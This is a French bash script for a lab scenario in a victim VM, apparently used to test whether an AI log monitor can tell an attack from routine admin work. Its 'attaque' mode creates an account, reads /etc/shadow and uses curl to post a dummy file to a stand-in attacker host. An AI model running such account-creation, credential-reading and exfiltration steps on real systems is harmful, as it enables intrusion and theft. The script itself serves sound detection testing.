#!/usr/bin/env bash
# Scénario 3, dans la VM victime, en root : l'attaquant est supposé avoir déjà une session privilégiée.
#   attaque  : crée un compte, lit /etc/shadow et envoie des données chez l'attaquant
#   legitime : crée seulement un compte, comme le ferait un administrateur
set -euo pipefail
# sudo écrit sa ligne de commande dans les journaux, et l'IA la lit. La variante arrive donc par l'entrée standard,
# sinon le mot « attaque » lui donnerait la réponse.
read -r MODE SOURCE
SOURCE=${SOURCE:-http://attaquant:8000}
case $MODE in attaque) COMPTE=support2 ;; legitime) COMPTE=stagiaire2 ;; *) echo "Usage : echo 'attaque|legitime [adresse]' | sudo bash $0"; exit 1 ;; esac
# Compte d'un essai précédent
if id "$COMPTE" >/dev/null 2>&1; then userdel -r "$COMPTE" 2>/dev/null || true; fi
useradd -m -s /bin/bash "$COMPTE"
# Sans mot de passe, Linux crée un compte déjà verrouillé. Celui-ci est aléatoire et n'est ni affiché ni gardé.
echo "$COMPTE:$(head -c 24 /dev/urandom | base64)" | chpasswd
date "+%F %T %z  compte $COMPTE créé, T1136.001 Local Account"
echo "État du compte (P : utilisable, L : verrouillé) : $(passwd -S "$COMPTE" | cut -d' ' -f1-2)"
[ "$MODE" = legitime ] && exit 0
sleep 4
cat /etc/shadow > /dev/null
date '+%F %T %z  lecture de /etc/shadow, T1003.008 /etc/passwd and /etc/shadow'
sleep 4
# Les vraies empreintes ne quittent pas la machine : un texte factice est envoyé à leur place.
F=$(mktemp); echo 'contenu factice du laboratoire' > "$F"
curl -fsS -m 15 --data-binary "@$F" "$SOURCE/"
rm -f "$F"
date '+%F %T %z  envoi vers l'"'"'attaquant, T1048.003 Exfiltration Over Unencrypted Non-C2 Protocol'
